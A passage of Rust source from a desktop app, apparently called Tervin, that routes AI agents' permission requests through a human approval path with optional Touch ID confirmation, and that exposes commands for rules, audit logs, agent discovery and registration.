            let recorded = recorded.wait() == Some(true);
            state.blocks.events.approval_answered(
                request_id,
                "denied",
                actor,
                request.thread_id.as_ref().map(|t| t.as_str()),
            );
            return serde_json::json!({
                "result": "denied",
                "command": null,
                "origin": null,
                "recorded": recorded,
            });
        }
        rules_engine::ResolveResult::ReEvaluate { request, command } => {
            // The request is gone, answered with an edit; whatever the edit raises is its own.
            state.blocks.events.approval_answered(
                request_id,
                "edited",
                actor,
                request.thread_id.as_ref().map(|t| t.as_str()),
            );
            ("re_evaluate", Some(command.clone()), None)
        }
        rules_engine::ResolveResult::Unknown => ("unknown", None, None),
        // Not a decision, like `unconfirmed`: no audit row, nobody woken, and the request
        // is still pending for an answer it does take.
        rules_engine::ResolveResult::Refused { reason } => {
            return serde_json::json!({ "result": ONCE_ONLY, "command": null, "reason": reason });
        }
    };

    serde_json::json!({ "result": kind, "command": command, "origin": origin })
}

/// The adapter passed the refusal on, but only the runtime knows whether it stopped the call.
pub const DELIVERED: &str = "delivered";

/// What [`resolve_request`] answers, and records after `approved`, when the agent the approval
/// was for had stopped waiting or gone, so it did not hear it.
pub const UNDELIVERED: &str = "undelivered";
const UNDELIVERED_DETAIL: &str =
    "The agent had stopped waiting for this answer, so it did not hear it and nothing ran on it.";
/// What follows `approved` when the agent's adapter did not report passing the approval on (#500).
pub(crate) const UNDELIVERED_APPROVAL: &str =
    "The agent may not have heard this approval: its runtime was \
     not reported taking it on, so it is not known that the call ran on it.";

/// What [`resolve_request`] answers when a decision was not put through because it was
/// not confirmed on the sensor.
///
/// A word of its own rather than `denied`, and the difference is the whole point: a
/// denial is a decision somebody took and is recorded as one, and this is the absence of
/// a decision — nothing ran, nothing was granted, no audit row exists, and the request is
/// still in `pending_requests()` waiting to be answered again.
///
/// `ApprovalSheet.tsx` matches on both of these, so they are wire vocabulary and not a
/// log line. `store.ts` publishes whatever word the host sends without interpreting it,
/// which is what lets a word be added here without a build of the workspace that predates
/// it recording a guess.
pub const UNCONFIRMED: &str = "unconfirmed";

/// What [`resolve_request`] answers when the answer was one a `once_only` request does
/// not take: a wider scope, an edit or a rule. Wire vocabulary beside [`UNCONFIRMED`],
/// and like it the absence of a decision: the request is still pending.
pub const ONCE_ONLY: &str = "once_only";

/// What [`resolve_request`] answers when nothing could be asked at all.
///
/// Kept apart from [`UNCONFIRMED`] because the two call for different things from the
/// reader: one means the prompt was answered no and there is nothing to fix, the other
/// means the machine could not put a prompt up and the setting cannot work until
/// something changes. Collapsing them would send somebody to System Settings for a
/// cancelled prompt, and leave somebody with no enrolled fingerprint pressing Approve
/// forever.
pub const UNAVAILABLE: &str = "unavailable";

/// The approved `decided` row's detail when the sensor confirmed it (spec 016 E9). An
/// approved row carries no other detail; `api.ts` holds the same sentence, read only there.
pub const TOUCH_ID_CONFIRMED: &str = "Confirmed with Touch ID before it was put through.";

/// Ask for a fingerprint where the user has asked to be asked, and refuse the resolution
/// if one does not arrive. `Ok(true)` is a confirmed fingerprint, `Ok(false)` nothing asked.
///
/// `Ok` means carry on and `Err(answer)` means stop — and stopping is deliberately the
/// *only* thing this can do besides nothing. It cannot approve, it cannot deny, and it
/// cannot record: a security check that could resolve a request in its own right would be
/// the second decision path that [`resolve_request`] exists to prevent.
///
/// The refusal writes no audit row, and that is not an omission. The audit table holds
/// decisions, and nothing was decided here: the request is still pending, the action is
/// still unrun, and the next press of Approve is the same decision arriving for the first
/// time. `ReEvaluate` and `Unknown` write nothing for the same reason.
///
/// The setting is read on every call rather than cached at startup, for the reason
/// [`HELP_PARSING_KEY`] is: it decides whether a security check runs, so turning it on has
/// to take effect on the next decision rather than on the next launch.
fn confirm_high_risk(
    state: &Arc<AppState>,
    request: &ApprovalRequest,
    outcome: &ApprovalOutcome,
) -> std::result::Result<bool, serde_json::Value> {
    use crate::macos::touch_id::{self, Gate, Verdict};

    // `touch_id::gate` never asks for a denial, and reading the setting to find that out
    // could hold one up behind whoever has the database.
    if matches!(outcome, ApprovalOutcome::Deny { .. }) {
        return Ok(false);
    }

    match touch_id::gate(&touch_id_requirement(state), request, outcome) {
        Gate::Proceed => Ok(false),
        Gate::Refuse(why) => Err(not_confirmed(UNAVAILABLE, why)),
        Gate::Confirm(reason) => match touch_id::sensor().confirm(&reason) {
            Verdict::Confirmed => Ok(true),
            Verdict::Refused(why) => Err(not_confirmed(
                UNCONFIRMED,
                format!("{why} Nothing has run and the request is still waiting in Tervin."),
            )),
            Verdict::Unavailable(why) => Err(not_confirmed(
                UNAVAILABLE,
                format!("{why} Nothing has run and the request is still waiting in Tervin."),
            )),
        },
    }
}

/// Whether a person asked to be asked for a fingerprint.
fn touch_id_requirement(state: &AppState) -> crate::macos::touch_id::Requirement {
    use crate::macos::touch_id::{self, Requirement};

    match state.store.kv_get(touch_id::SETTING_KEY) {
        Ok(stored) => touch_id::requirement(stored.as_deref()),
        // Deliberately not folded into "absent means off". A missing row is the user not
        // having asked for this; a table that will not answer is Tervin not knowing what
        // it promised, and only one of the two is safe to read as "no gate here".
        Err(e) => Requirement::Unreadable(e.to_string()),
    }
}

/// The answer a caller gets when a decision was not put through.
///
/// `command` is null, and it has to be: the field is what the renderer runs, and a
/// decision that was not confirmed must not hand anybody something to run. `reason` is
/// the sentence somebody reads — verbatim from macOS where macOS had one, because
/// "Biometry is locked out" and "No identities are enrolled" call for different things.
fn not_confirmed(result: &'static str, reason: String) -> serde_json::Value {
    tracing::info!("an approval was not confirmed: {reason}");
    serde_json::json!({
        "result": result,
        "command": serde_json::Value::Null,
        "reason": reason,
    })
}

/// The request behind an id, for a surface that has to draw one before answering it.
///
/// [`rules_pending`] serves the approval sheet, which draws every waiting request at
/// once. A notification banner or a menu bar row is about exactly one, and it cannot
/// render that one honestly without reading it first: `interceptable` is the difference
/// between "Approve" and "Acknowledge" in `ApprovalSheet.tsx`, and a banner that offered
/// to approve something Tervin could only watch would be presenting an observation as a
/// gate. `risk.level` is the other field a caller outside the sheet needs, because a
/// high-risk action is the one spec 18.4b puts behind a biometric prompt.
///
/// `None` once the request is resolved, which is also how a banner that has been sitting
/// on a lock screen learns the decision was already taken somewhere else.
pub fn pending_request(
    state: &Arc<AppState>,
    id: &tervin_core::RequestId,
) -> Option<ApprovalRequest> {
    state
        .rules
        .pending_requests()
        .into_iter()
        .find(|request| &request.id == id)
}

/// Emitted when a permission was answered somewhere the webview could not see.
///
/// The workspace repopulates `pendingApprovals` from `rules_pending` whenever it hears
/// a Thread ask for one; nothing told it a request had *stopped* being pending, because
/// until slice 18.1c every answer came from the webview itself. Without this, approving
/// from a banner leaves the sheet on screen offering a decision that would come back
/// `unknown` — a question that has been answered still being asked.
pub const APPROVAL_RESOLVED_EVENT: &str = "rules://resolved";

/// Emitted when a program's banner was clicked: `{ paneId }`, the backend pane id.
///
/// An event rather than a command, because the click arrives in the host and the
/// webview only has to act on it; it gives the webview no new way to ask for anything.
pub const PANE_FOCUS_REQUEST_EVENT: &str = "pane://focus-request";

/// What a banner's button did.
///
/// Returned rather than acted on, because two of the three outcomes are not this
/// function's to carry out: bringing a window forward needs a window, and saying
/// nothing happened needs somewhere to say it.
#[derive(Debug)]
pub enum BannerAnswer {
    /// The request was answered. Carries what [`resolve_request`] returned, which is
    /// the same JSON the sheet gets back.
    Decided(serde_json::Value),
    /// Show the request in Tervin. Nothing was decided and the request is still
    /// pending.
    Foreground,
    /// A program's banner was clicked: bring Tervin forward and put the keyboard in the
    /// pane it came from. Carries that pane's backend id.
    FocusPane(String),
    /// Nothing happened, and why. The sentence is the user-facing one.
    Ignored(&'static str),
}

/// Answer a permission from the notification banner.
///
/// Spec 18's constraint for this route is a sentence: an approval answered from a
/// banner must be *the same decision path* as the in-app sheet — same Rules
/// classification, same audit entry, same `enforceable` flag. So this function does not
/// decide anything. It reads which button was pressed, turns that into an
/// [`ApprovalOutcome`] through [`crate::macos::notify::approval::action_for`], and hands
/// it to [`resolve_request`], which is the body `rules_resolve` runs for the sheet. Rules
/// is not consulted a second time, no audit row is written here, and no grant is
/// recorded — those all happen exactly once, in the one place they happened before.
///
/// Two guards before any of that, and both are refusals rather than best guesses:
///
/// - **A banner that is not an approval is not an approval.** One delegate serves every
///   notification Tervin posts, so a tap on a finished Thread's banner arrives here too.
///   The category identifier is what separates them, and a response carrying one Tervin
///   did not post an approval under only ever brings the window forward.
/// - **A request nobody is holding is not answered.** [`pending_request`] returning
///   `None` is how a banner left on a lock screen learns the decision was already taken
///   in the app. Putting the answer through anyway would reach `ResolveResult::Unknown`
///   and be harmless, but it would also mean this path could not tell a late press from
///   a wrong id — and the user is told which it was.
///
/// Since slice 18.4b there is a third way for a press to decide nothing: with Touch ID
/// required, [`resolve_request`] can refuse to put the decision through. That comes back
/// as [`BannerAnswer::Ignored`] rather than as a `Decided` carrying the word, and the
/// distinction is not cosmetic — `Ignored` is what makes the window say a sentence about
/// it and leave the pending set alone, which is exactly what happened.
pub fn answer_from_banner(
    state: &Arc<AppState>,
    response: &crate::macos::notify::approval::Response,
) -> BannerAnswer {
    use crate::macos::notify::approval;

    if response.category != approval::CATEGORY_GATE
        && response.category != approval::CATEGORY_OBSERVED
    {
        // A program's banner names its pane in its id, and a click goes there. It has no
        // category and so no buttons, so any response to it is that click.
        if let Some(pane) =
            crate::macos::notify::program::pane_from_notification_id(&response.notification)
        {
            return BannerAnswer::FocusPane(pane.to_string());
        }
        // A finished Thread or a long command. Tapping one has always brought Tervin
        // forward and still does; there is nothing else it could mean.
        return BannerAnswer::Foreground;
    }

    match approval::action_for(&response.action) {
        approval::BannerAction::Foreground => BannerAnswer::Foreground,
        approval::BannerAction::Ignore(why) => BannerAnswer::Ignored(why),
        approval::BannerAction::Decide(outcome) => {
            let id = tervin_core::RequestId::from_external(&response.notification);
            if pending_request(state, &id).is_none() {
                return BannerAnswer::Ignored(
                    "That request was already answered in Tervin, so the banner had nothing \
                     left to decide.",
                );
            }
            let answer = resolve_request(state, response.notification.as_str(), outcome, "user");
            // A decision the sensor did not confirm is not a decision, and the banner is
            // one of the two surfaces where saying so matters most: the window may not
            // even be on screen, so without a sentence the press would look like a
            // button that did nothing.
            match not_decided(&answer) {
                Some(why) => BannerAnswer::Ignored(why),
                None => BannerAnswer::Decided(answer),
            }
        }
    }
}

/// What [`UNCONFIRMED`] is told to somebody who answered outside the window.
///
/// Shorter than the approval sheet's own sentence and deliberately: this one goes on the
/// notice rail, which has no room for the remedy, and there is none to give — a prompt
/// that was cancelled needs nothing fixed.
pub const NOT_CONFIRMED_NOTICE: &str =
    "Touch ID did not confirm that, so nothing was decided. The action has not run and \
     the request is still waiting in Tervin.";

/// What [`ONCE_ONLY`] is told to somebody who answered outside the window.
pub const ONCE_ONLY_NOTICE: &str =
    "That request can only be approved once or denied, so nothing was decided. It is \
     still waiting in Tervin.";

/// What [`UNAVAILABLE`] is told to the same person.
///
/// The half they can act on is where the machine's own answer is written down, so the
/// sentence ends by naming it rather than by repeating it.
pub const COULD_NOT_ASK_NOTICE: &str =
    "Tervin could not ask for a fingerprint, so nothing was decided. The action has not \
     run and the request is still waiting. Settings › macOS says what this Mac reported.";

/// The sentence to say when a press decided nothing, or `None` when it decided something.
///
/// Read off [`resolve_request`]'s own answer rather than re-derived, and shared by the
/// notification banner and the menu bar extra for the reason
/// `notify::approval::DENIED_BY_THE_USER` is shared: the two surfaces that answer a
/// permission without the window in front of you describe one outcome, and two copies of
/// that description are two things that can drift. Both of them need it — a refusal that
/// says nothing on either looks like a control that is broken, on the surface where there
/// is no sheet on screen to look at instead.
pub fn not_decided(answer: &serde_json::Value) -> Option<&'static str> {
    match answer["result"].as_str() {
        Some(UNCONFIRMED) => Some(NOT_CONFIRMED_NOTICE),
        Some(UNAVAILABLE) => Some(COULD_NOT_ASK_NOTICE),
        Some(ONCE_ONLY) => Some(ONCE_ONLY_NOTICE),
        _ => None,
    }
}

/// Add a deny rule from Settings (spec 006). See [`add_user_rule`].
#[tauri::command]
pub async fn rules_add(
    state: State<'_, Arc<AppState>>,
    draft: RuleDraft,
) -> Result<rules_engine::PolicyRule> {
    let state = state.inner().clone();
    blocking(move || add_user_rule(&state, draft)).await
}

/// Remove a rule the person added (spec 006). See [`remove_user_rule`].
#[tauri::command]
pub async fn rules_remove(
    window: tauri::Window,
    state: State<'_, Arc<AppState>>,
    id: String,
) -> Result<bool> {
    from_the_main_window(&window)?;
    let state = state.inner().clone();
    blocking(move || remove_user_rule(&state, &id)).await
}

/// Switch built-in rules that ask off or on, from Settings (spec 006 T028, T030). See
/// [`switch_built_in_rules`].
#[tauri::command]
pub async fn rules_switch(
    window: tauri::Window,
    state: State<'_, Arc<AppState>>,
    ids: Vec<String>,
    on: bool,
) -> Result<()> {
    from_the_main_window(&window)?;
    let state = state.inner().clone();
    blocking(move || switch_built_in_rules(&state, &ids, on)).await
}

#[tauri::command]
pub async fn audit_recent(
    state: State<'_, Arc<AppState>>,
    limit: usize,
) -> Result<Vec<block_engine::AuditRecord>> {
    let store = state.store.clone();
    blocking(move || {
        store
            .recent_audit(limit.min(1000))
            .map_err(CommandError::from)
    })
    .await
}

/// The permission decisions [`audit_recent`] should list and SQLite would not take (#441).
///
/// Its own command because whatever kept them out may keep the log from being read, and
/// because where one belongs among the rows that were written is not known.
#[tauri::command]
pub fn audit_unrecorded(state: State<'_, Arc<AppState>>) -> Vec<block_engine::AuditRecord> {
    state.recorder.rows().unrecorded()
}

// ============================================================ agents

/// What the user configured, read from disk and nothing else.
///
/// Deliberately separate from [`AgentsDiscovery`]. These two answer different
/// questions — "what did I set up?" and "what is on this machine?" — and only the
/// second one has to leave the process to find out. Serving them together meant a
/// profile the user had written by hand could not be shown until every agent binary
/// on the machine had been probed, and could not be shown *at all* if one of those
/// probes failed: the whole command returned an error, the UI had no profiles, and
/// it said "No agent profile configured" to a user with five of them.
#[derive(Debug, Serialize)]
pub struct AgentsOverview {
    pub profiles: Vec<AgentProfile>,
    pub default_profile: Option<String>,
    /// What each runtime accepts at launch, keyed by runtime id.
    ///
    /// Static choices reach the composer before discovery. Adapters with observed
    /// catalogues fill their caches during discovery, after which the window reads
    /// this overview again. Reading choices here never launches a probe.
    pub launch_options: std::collections::BTreeMap<String, agent_runtime::LaunchOptions>,
    /// What each runtime is, keyed by runtime id, from the adapter's own declaration.
    ///
    /// Here for the same reason `launch_options` is — the composer draws its profile
    /// picker before anything has been probed — and because a profile alone cannot say
    /// what kind of thing it names. A model endpoint's profile has no binary and no
    /// environment, so the picker drew it as a bare name between two agents: the same
    /// row shape for something that answers and something that edits files. The tier is
    /// the distinction, and it belongs to the runtime rather than to the profile, so it
    /// is read off the registry rather than inferred from the id's spelling.
    ///
    /// Discovery carries a tier too, and this is deliberately not that one: discovery
    /// costs a subprocess per adapter and may never arrive, and a marker that appears a
    /// second after the picker opens is one the reader has already decided without.
    pub tiers: std::collections::BTreeMap<String, tervin_core::Tier>,
    /// Whether each runtime can be told a model, keyed by runtime id: the adapter's own
    /// declaration, as `tiers` is, and never an observation.
    ///
    /// Here and not with discovery for the reason `tiers` is: the default-agent chip and
    /// the composer decide whether to draw a model before any probe has run, and a runtime
    /// that declared it cannot be told one must not have one drawn for it in the meantime.
    /// A configured Claude profile before any Thread reads `Supported` here because the
    /// adapter says it can take a model, not because a launch showed it.
    pub model_selection: std::collections::BTreeMap<String, tervin_core::CapabilityLevel>,
    /// The program names Tervin knows as agents, so a restore can tell a saved pane that may
    /// start one (#434).
    pub agent_programs: Vec<String>,
    /// Where the files the UI mentions actually are.
    ///
    /// Resolved rather than written into the interface, because the location differs by
    /// platform: an interface that names `~/.config/tervin` on macOS is telling the
    /// user to look somewhere that does not exist.
    pub profiles_path: String,
    pub mcp_path: String,
}

/// What Tervin found on the machine. Every field here costs a subprocess.
#[derive(Debug, Serialize)]
pub struct AgentsDiscovery {
    pub discovered: Vec<agent_runtime::Discovery>,
    /// Profiles Tervin found but has not adopted.
    pub import_candidates: Vec<ImportCandidate>,
}

/// Whether each runtime can be told a model, keyed by runtime id.
///
/// A copy of each adapter's own declaration and never an observation: nothing is
/// spawned, and no level here may differ from `capabilities().model_selection`.
pub fn model_selection_by_runtime(
    adapters: &[Arc<dyn agent_runtime::AgentRuntime>],
) -> std::collections::BTreeMap<String, tervin_core::CapabilityLevel> {
    adapters
        .iter()
        .map(|a| (a.runtime_id().to_string(), a.capabilities().model_selection))
        .collect()
}

/// Every agent program Tervin ships an integration for, and every one a profile names.
///
/// What the file says now as well as what was loaded, which can be older than it. Empty, which
/// the window takes for no answer and holds every saved program for that launch, where the file
/// is there and cannot be read: an agent only it names could not be told from another (#484).
fn agent_programs_for_restore(profiles: &[AgentProfile], file: &Path) -> Vec<String> {
    let on_disk = match ProfileConfig::read(file) {
        Ok(config) => config.profiles,
        // Asked of the link itself, so one whose target is away is not a file nobody wrote.
        Err(_)
            if std::fs::symlink_metadata(file)
                .is_err_and(|e| e.kind() == std::io::ErrorKind::NotFound) =>
        {
            Vec::new()
        }
        Err(_) => return Vec::new(),
    };
    let own = profiles
        .iter()
        .chain(&on_disk)
        .filter_map(|profile| Path::new(&profile.binary).file_name())
        .map(|name| name.to_string_lossy().into_owned());
    agent_runtime::agent_programs()
        .into_iter()
        .chain(own)
        .collect()
}

/// The user's own configuration. Cheap, local, and cannot fail on a missing binary.
#[tauri::command]
pub async fn agents_overview(state: State<'_, Arc<AppState>>) -> Result<AgentsOverview> {
    let profiles = state.profiles.read().clone();
    // Declarations and cached catalogues keep this a lock and a map with nothing
    // spawned. One snapshot for both avoids two answers about one registry.
    let adapters = state.agents.read().snapshot();
    let launch_options = adapters
        .iter()
        .map(|a| (a.runtime_id().to_string(), a.launch_options()))
        .collect();
    let tiers = adapters
        .iter()
        .map(|a| (a.runtime_id().to_string(), a.capabilities().tier))
        .collect();
    let model_selection = model_selection_by_runtime(&adapters);

    Ok(AgentsOverview {
        agent_programs: agent_programs_for_restore(&profiles.profiles, &ProfileConfig::path()),
        default_profile: profiles.default_profile,
        profiles: profiles.profiles,
        launch_options,
        tiers,
        model_selection,
        profiles_path: tervin_core::paths::abbreviate(&ProfileConfig::path()),
        mcp_path: tervin_core::paths::abbreviate(&agent_runtime::McpConfig::path()),
    })
}

/// Read one runtime's model catalogue on a person's press (spec 003 FR-005).
///
/// For a runtime whose discovery does not read its models because reading them starts
/// its host: Muse's starts `muse serve --provider echo`. Every other runtime refuses in
/// its own words. Nothing is returned: the window re-reads `agents_overview`, which reads
/// the catalogue as it reads every other cached one.
#[tauri::command]
pub async fn runtime_read_models(
    state: State<'_, Arc<AppState>>,
    runtime_id: String,
) -> Result<()> {
    let runtime = state.agents.read().get(&runtime_id).ok_or_else(|| {
        CommandError::new(
            "runtime_read_models",
            format!("No runtime `{runtime_id}` is registered."),
        )
    })?;
    runtime
        .read_models()
        .await
        .map_err(|e| CommandError::new("runtime_read_models", e))
}

/// Probe every adapter and every generic agent.
///
/// The loop's body lives in `agent-runtime` rather than here: it was also written in
/// `RuntimeRegistry::discover_all`, and the fix for probing every endpoint one timeout
/// at a time had to be made in both places or in neither.
async fn discover_agents(state: &AppState) -> Vec<agent_runtime::Discovery> {
    // Snapshot under the lock, then release it: discovery spawns processes and
    // must not hold the registry lock while it awaits them.
    let adapters = state.agents.read().snapshot();
    agent_runtime::registry::discover_snapshot(adapters).await
}

/// What is installed. Slow and failure-prone by nature, which is why it stands alone.
#[tauri::command]
pub async fn agents_discovery(state: State<'_, Arc<AppState>>) -> Result<AgentsDiscovery> {
    // Kept for Model providers, which draws its endpoints from this answer rather than
    // probing them again; of two overlapping calls, the one started last is kept.
    let discovered = state
        .discovery
        .discover(discover_agents(state.inner()))
        .await;

    let existing: Vec<String> = state
        .profiles
        .read()
        .profiles
        .iter()
        .map(|p| p.id.clone())
        .collect();

    let import_candidates = blocking(move || {
        Ok(agent_runtime::profile::import_candidates()
            .into_iter()
            .filter(|c| !existing.contains(&c.profile.id))
            .collect::<Vec<_>>())
    })
    .await?;

    Ok(AgentsDiscovery {
        discovered,
        import_candidates,
    })
}

/// Settings, Agent tools: what each agent host says it has installed (spec 004, US3).
///
/// Writes nothing and reads no file contents: two `list --json` commands per host, each
/// bounded by `host_plugins::HOST_LIST_TIMEOUT`, on the blocking pool because they wait.
#[tauri::command]
pub async fn host_plugins() -> Result<crate::host_plugins::HostPlugins> {
    blocking(|| Ok(crate::host_plugins::read())).await
}

/// Settings, Model providers: one row per provider (spec 009).
///
/// Sends nothing and starts no process: the endpoints are the discovery `agents_discovery`
/// last cached, a CLI is looked up without starting a login shell, and a variable is read by
/// name and presence. On the blocking pool because the CLI lookups may wait up to
/// `providers::STATUS_LOOKUP_WAIT` together.
#[tauri::command]
pub async fn providers_status(
    state: State<'_, Arc<AppState>>,
) -> Result<crate::providers::ProvidersStatus> {
    let state = state.inner().clone();
    blocking(move || Ok(crate::providers::status_from_state(&state))).await
}

/// Settings, Model providers: one press of a row's Test button (spec 009).
///
/// Both arguments are closed enums, so an unknown provider or action fails before this body
/// runs, and the row is then asked whether it offers the action; nothing in the arguments can
/// name a host, a header, a variable or a command. On the blocking pool, because a press may
/// wait for the login shell or a CLI.
#[tauri::command]
pub async fn provider_test(
    provider_id: agent_runtime::models::ProviderId,
    action: crate::providers::TestAction,
) -> Result<crate::providers::TestResult> {
    blocking(move || {
        tokio::runtime::Handle::current()
            .block_on(crate::providers::test(provider_id, action))
            .map_err(|refusal| CommandError::new("not_offered", refusal))
    })
    .await
}

/// One runtime's blind spot, with the name a person reads instead of the id.
#[derive(Debug, Serialize)]
pub struct UnclassifiedRuntime {
    pub runtime_id: String,
    /// What the runtime calls itself, falling back to the id when nothing installed
    /// answers to it — an event recorded by a runtime later removed still has to say
    /// whose it was.
    pub runtime_name: String,
    pub count: u64,
    pub newest_summary: String,
    pub newest_ts: String,
    pub raw_pointer: Option<String>,
    /// `None` means no body is stored, which is not the same as stored-and-intact.
    pub raw_redacted: Option<bool>,
}

/// What Tervin has recorded but could not classify, per runtime.
///
/// The honesty rule's own instrumentation. `CONTRIBUTING.md` requires an adapter to
/// keep what it cannot model rather than dropping it, and every adapter does — but a
/// kept event nobody counts is only a slower kind of silence. This is the count that
/// turns the next protocol change from a bug report into a glance.
///
/// Answered from the store rather than from the Threads this session has loaded,
/// because the question is about everything the machine has seen. Runtimes with
/// nothing unclassified are absent from the answer rather than present with zero.
#[tauri::command]
pub async fn agents_unclassified(
    state: State<'_, Arc<AppState>>,
) -> Result<Vec<UnclassifiedRuntime>> {
    let store = state.store.clone();
    // Resolved before the hop onto the blocking pool, for the reason
    // `review_attribution` resolves it there: the registry is a lock in this process,
    // and holding it across a thread boundary would put every Thread launch behind
    // whatever this is waiting on.
    let names = runtime_display_names(&state.agents.read());
    blocking(move || {
        let rows = store.unclassified_counts().map_err(CommandError::from)?;
        Ok(rows
            .into_iter()
            .map(|row| UnclassifiedRuntime {
                runtime_name: names
                    .get(&row.runtime_id)
                    .cloned()
                    .unwrap_or_else(|| row.runtime_id.clone()),
                runtime_id: row.runtime_id,
                count: row.count,
                newest_summary: row.newest_summary,
                newest_ts: row.newest_ts,
                raw_pointer: row.raw_pointer,
                raw_redacted: row.raw_redacted,
            })
            .collect())
    })
    .await
}

/// The body a runtime actually sent, behind an event's raw pointer.
///
/// Read-only and local: `raw_payloads` holds only what an adapter already stashed
/// while normalising, and this hands back exactly that text. `None` means nothing is
/// stored under the pointer — an event whose adapter kept no body, or one whose body
/// retention has already pruned — and the caller has to say so rather than draw an
/// empty sheet.
///
/// Whether the stored text was redacted is *not* answered here; it is on the event and
/// on [`UnclassifiedRuntime::raw_redacted`], and a payload shown without that mark
/// claims to be the original.
#[tauri::command]
pub async fn event_raw_payload(
    state: State<'_, Arc<AppState>>,
    pointer: String,
) -> Result<Option<String>> {
    let store = state.store.clone();
    blocking(move || store.raw_payload(&pointer).map_err(CommandError::from)).await
}

/// Every skill folder found in the directories the host table names (spec 038, part B).
///
/// What crosses is discovery's answer: names, descriptions, folders, file paths and sizes, the
/// frontmatter as written, digests. No file's contents beyond the frontmatter.
#[derive(Debug, Serialize)]
pub struct SkillsView {
    pub discovered: agent_runtime::skills::Discovered,
    /// The table, with its citations, so a row can say which host reads its directory.
    pub hosts: &'static [agent_runtime::skills::HostDir],
    /// The project this was read from, abbreviated for a sentence.
    pub project_root: String,
    /// The same project as the window's environment keys it, so a list read for the project
    /// the window has since left is never drawn as this one's.
    pub project_key: String,
}

/// Discovery for one project and home. A pure read; the command only supplies the two.
pub fn skills_view(root: &Path, home: &Path) -> SkillsView {
    SkillsView {
        discovered: agent_runtime::skills::discover(root, home),
        hosts: agent_runtime::skills::HOST_SKILL_DIRS,
        project_root: tervin_core::paths::abbreviate(root),
        project_key: crate::work::project_key(root),
    }
}

/// The skills on this machine and in the open project, with the hosts documented to read
/// each. Writes, runs and sends nothing.
#[tauri::command]
pub async fn skills_list(state: State<'_, Arc<AppState>>) -> Result<SkillsView> {
    let root = state.project_root();
    blocking(move || {
        // A filesystem walk, so off the UI thread, with the fallback `project_instructions`
        // uses: an unknown home is a root with no skill directories in it.
        let home = dirs::home_dir().unwrap_or_else(|| PathBuf::from("/"));
        Ok(skills_view(&root, &home))
    })
    .await
}

/// What other tools have already written into this project.
#[derive(Debug, Serialize)]
pub struct ProjectInstructions {
    pub discovered: agent_runtime::instructions::Discovered,
    /// MCP servers found in another tool's configuration that Tervin could adopt.
    ///
    /// Offered, never applied: Tervin supplies MCP servers to ACP agents, so copying
    /// one here genuinely adds tools to an agent, which is the user's call.
    pub adoptable: Vec<agent_runtime::McpAdoption>,
    /// The project this was read from, so the panel can never be ambiguous about
    /// which directory it is describing.
    pub project_root: String,
}

/// Report instruction files and MCP configuration already present in the project.
///
/// Read-only, and reads names rather than contents. Which of these a given runtime
/// will actually obey is decided in [`agent_runtime::instructions::readership`], and
/// the UI asks per runtime rather than presenting one list as universal, because the
/// same `CLAUDE.md` is in force for Claude Code and ignored by Codex.
#[tauri::command]
pub async fn project_instructions(state: State<'_, Arc<AppState>>) -> Result<ProjectInstructions> {
    let root = state.project_root();
    // Tervin's own configured servers, so an offer to adopt can say whether it would
    // overwrite one that is already there.
    let existing: Vec<String> = agent_runtime::McpConfig::load()
        .0
        .enabled()
        .map(|(name, _)| name.clone())
        .collect();

    blocking(move || {
        // A filesystem walk, so off the UI thread. `home_dir` is resolved here rather
        // than inside discovery so the walk itself stays testable against temporary
        // directories.
        let home = dirs::home_dir().unwrap_or_else(|| PathBuf::from("/"));
        let discovered = agent_runtime::instructions::discover(&root, &home);
        let adoptable = agent_runtime::adoption_candidates(&discovered.mcp, &existing);
        Ok(ProjectInstructions {
            discovered,
            adoptable,
            project_root: tervin_core::paths::abbreviate(&root),
        })
    })
    .await
}

/// Register a user-configured agent that speaks the Agent Client Protocol.
///
/// This is the payoff of integrating with a protocol rather than with vendors: an
/// agent Tervin has never heard of becomes a full structured integration — plans,
/// tool events, and a real permission gate — from a command line typed in Settings.
///
/// The profile is saved too, so the agent is selectable immediately rather than
/// registered but invisible.
#[tauri::command]
pub async fn agents_add_acp(
    state: State<'_, Arc<AppState>>,
    display_name: String,
    binary: String,
    args: Vec<String>,
) -> Result<agent_runtime::Discovery> {
    let runtime_id = add_acp_agent(&state, &display_name, &binary, args)?;
    let discovery = state
        .agents
        .read()
        .get(&runtime_id)
        .ok_or_else(|| CommandError::new("no_adapter", "The agent was not registered."))?;
    Ok(discovery.discover().await)
}

/// What [`agents_add_acp`] does to the running app: register the adapter and save the
/// profile. Apart from the command, which a test cannot call without a window, so a test
/// can add an agent the way Settings does. Returns the runtime id.
pub fn add_acp_agent(
    state: &AppState,
    display_name: &str,
    binary: &str,
    args: Vec<String>,
) -> Result<String> {
    let (spec, profile) = added_acp_agent(display_name, binary, args)?;
    let runtime_id = profile.runtime_id.clone();
    // Registering it would replace the built-in for this session, and the profile saved
    // would resolve to the built-in after a restart, which `resolve_launch` then refuses.
    if let Some(built_in) = built_in_named(&runtime_id) {
        return Err(CommandError::new(
            "invalid_agent",
            format!(
                "`{}` would be added under the id `{runtime_id}`, which is Tervin's own \
                 {built_in} adapter, and after a restart the two could not be told apart. \
                 Add it under another name.",
                profile.name
            ),
        ));
    }

    {
        let arbiter = state.arbiter();
        state.agents.write().add_acp_agent(spec, arbiter);
    }

    let mut config = state.profiles.read().clone();
    config.profiles.retain(|p| p.id != profile.id);
    config.profiles.push(profile);
    config
        .save()
        .map_err(|e| CommandError::new("save_profiles", e))?;
    *state.profiles.write() = config;
    Ok(runtime_id)
}

/// The adapter spec and the profile [`add_acp_agent`] registers.
fn added_acp_agent(
    display_name: &str,
    binary: &str,
    args: Vec<String>,
) -> Result<(agent_runtime::AcpAgentSpec, AgentProfile)> {
    let display_name = display_name.trim().to_string();
    let binary = binary.trim().to_string();
    if display_name.is_empty() || binary.is_empty() {
        return Err(CommandError::new(
            "invalid_agent",
            "An ACP agent needs a name and a command.",
        ));
    }

    // Suffixed so `is_model_endpoint_id` cannot take an agent someone called "Local
    // helper" for a model endpoint, and so the id cannot collide with a generic entry
    // for the same tool. Deciding the tier is no longer among its jobs:
    // `RuntimeRegistry::tier_for` reads the adapter this call goes on to register.
    let runtime_id = format!("{}-acp", slug(&display_name));
    let spec = agent_runtime::AcpAgentSpec {
        runtime_id: runtime_id.clone(),
        display_name: display_name.clone(),
        binary: binary.clone(),
        // None here: the profile below holds them all, every launch copies the profile's
        // (`thread_start`, the Task launch), and the adapter appends the spec's after
        // those, so arguments on both were passed twice.
        args: Vec::new(),
        note: "A user-configured agent speaking the Agent Client Protocol. Tervin Rules \
               gate every action it asks about."
            .to_string(),
        install_hint: String::new(),
    };
    let profile = AgentProfile {
        id: runtime_id.clone(),
        name: display_name,
        runtime_id,
        binary,
